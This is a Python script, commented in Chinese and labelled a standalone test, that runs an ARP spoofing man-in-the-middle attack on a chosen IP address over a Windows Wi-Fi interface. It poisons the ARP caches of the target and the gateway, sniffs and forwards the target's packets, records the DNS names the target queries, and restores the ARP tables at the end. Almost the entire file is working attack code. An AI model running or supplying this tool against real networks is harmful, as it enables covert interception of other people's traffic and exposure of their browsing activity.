#!/usr/bin/env python3
"""
独立测试：ARP 欺骗 20 秒，实时打印统计
用法（管理员）: python test_spoof.py <目标IP> [秒数]    例: python test_spoof.py 192.168.1.100 20
"""
import sys
import threading
import time

from scapy.all import ARP, Ether, IP, DNS, srp, sendp, sniff
from scapy.arch.windows import get_windows_if_list

TARGET = sys.argv[1] if len(sys.argv) > 1 else "172.20.152.35"
DURATION = int(sys.argv[2]) if len(sys.argv) > 2 else 20


def pick_wlan():
    for i in get_windows_if_list():
        d = i.get("description", "")
        if "WiFi" in d or "Wireless" in d:
            v4 = [x for x in i.get("ips", []) if ":" not in x and not x.startswith("169.254")]
            if v4:
                return f"\\Device\\NPF_{i['guid']}", d, i.get("mac", ""), v4[0]
    return None, None, None, None


def gateway(alias="WLAN"):
    """只从指定网卡读取网关，避免取到 VPN 的"""
    import re
    import subprocess
    # 方法1: PowerShell 精确查询
    try:
        cmd = ('powershell -NoProfile -Command '
               '"(Get-NetIPConfiguration -InterfaceAlias \'%s\').'
               'IPv4DefaultGateway.NextHop"' % alias)
        out = subprocess.check_output(cmd, shell=True, timeout=15)
        for enc in ("utf-8", "gbk", "latin-1"):
            try:
                txt = out.decode(enc)
                break
            except Exception:
                continue
        else:
            txt = ""
        for line in txt.splitlines():
            line = line.strip()
            if re.match(r"^\d{1,3}(\.\d{1,3}){3}$", line):
                return line
    except Exception:
        pass

    # 方法2: 解析 ipconfig /all，找 WLAN 段落
    try:
        out = subprocess.check_output("ipconfig", shell=True).decode("gbk", errors="replace")
        blocks = out.split("\n\n")
        for b in blocks:
            if alias in b or "Wi-Fi" in b or "无线" in b:
                for line in b.splitlines():
                    if "默认网关" in line or "Default Gateway" in line:
                        m = re.search(r"(\d{1,3}(?:\.\d{1,3}){3})", line)
                        if m:
                            return m.group(1)
    except Exception:
        pass
    return None


def resolve(npf, ip, tries=3):
    for _ in range(tries):
        ans, _u = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
                      iface=npf, timeout=2, verbose=0)
        for _s, r in ans:
            return r.hwsrc
        time.sleep(0.3)
    return None


def main():
    npf, desc, mymac, myip = pick_wlan()
    gw = gateway()
    print("=" * 60)
    print(f"  网卡   {desc}  ({myip})")
    print(f"  本机   {mymac}")
    print(f"  网关   {gw}")
    print(f"  目标   {TARGET}")
    print("=" * 60)

    tmac = resolve(npf, TARGET)
    if not tmac:
        print("[X] 目标无响应")
        return
    gmac = resolve(npf, gw)
    if not gmac:
        print("[X] 网关无响应")
        return
    print(f"  目标 MAC  {tmac}")
    print(f"  网关 MAC  {gmac}")
    print()

    running = {"v": True}
    stats = {"arp": 0, "rx": 0, "fwd": 0, "dns": []}
    lock = threading.Lock()

    def spoof():
        while running["v"]:
            try:
                p1 = Ether(dst=tmac) / ARP(op=2, psrc=gw, hwsrc=mymac, pdst=TARGET, hwdst=tmac)
                p2 = Ether(dst=gmac) / ARP(op=2, psrc=TARGET, hwsrc=mymac, pdst=gw, hwdst=gmac)
                sendp([p1, p2], iface=npf, verbose=0)
                with lock:
                    stats["arp"] += 2
            except Exception as e:
                print("[spoof err]", e)
            time.sleep(1.5)

    def on_pkt(pkt):
        if not running["v"]:
            return
        try:
            if Ether not in pkt or IP not in pkt:
                return
            if pkt[Ether].dst.lower() != mymac.lower():
                return
            with lock:
                stats["rx"] += 1
            if DNS in pkt and pkt[DNS].qr == 0 and pkt[DNS].qd:
                q = pkt[DNS].qd.qname.decode(errors="replace").rstrip(".")
                with lock:
                    stats["dns"].append(q)
            # 转发
            if pkt[IP].src == TARGET:
                sendp(Ether(src=mymac, dst=gmac) / pkt[IP], iface=npf, verbose=0)
            elif pkt[IP].dst == TARGET:
                sendp(Ether(src=mymac, dst=tmac) / pkt[IP], iface=npf, verbose=0)
            else:
                return
            with lock:
                stats["fwd"] += 1
        except Exception:
            pass

    def sniffer():
        try:
            sniff(iface=npf, prn=on_pkt, store=False,
                  filter=f"host {TARGET}", timeout=DURATION + 5)
        except Exception as e:
            print("[sniff err]", e)

    threading.Thread(target=spoof, daemon=True).start()
    threading.Thread(target=sniffer, daemon=True).start()
    print(f"[+] 开始欺骗，持续 {DURATION} 秒")
    print("    >>> 现在去刷手机（微信/网页/视频）<<<")
    print()

    for i in range(DURATION):
        time.sleep(1)
        with lock:
            a, r, f = stats["arp"], stats["rx"], stats["fwd"]
            d = len(stats["dns"])
        print(f"  [{i+1:02d}s] ARP={a:<4} 捕获={r:<4} 转发={f:<4} DNS={d}")

    running["v"] = False
    time.sleep(0.5)

    print()
    print("=" * 60)
    print(f"  总计: ARP={stats['arp']}  捕获={stats['rx']}  转发={stats['fwd']}  DNS={len(stats['dns'])}")
    if stats["dns"]:
        print("  DNS 记录:")
        for q in stats["dns"][:20]:
            print(f"    {q}")
    print("=" * 60)

    print("\n[恢复 ARP 表]")
    p1 = Ether(dst=tmac) / ARP(op=2, psrc=gw, hwsrc=gmac, pdst=TARGET, hwdst=tmac)
    p2 = Ether(dst=gmac) / ARP(op=2, psrc=TARGET, hwsrc=tmac, pdst=gw, hwdst=gmac)
    for _ in range(5):
        sendp([p1, p2], iface=npf, verbose=0)
        time.sleep(0.25)
    print("[OK] 已恢复 ARP 表")


if __name__ == "__main__":
    main()
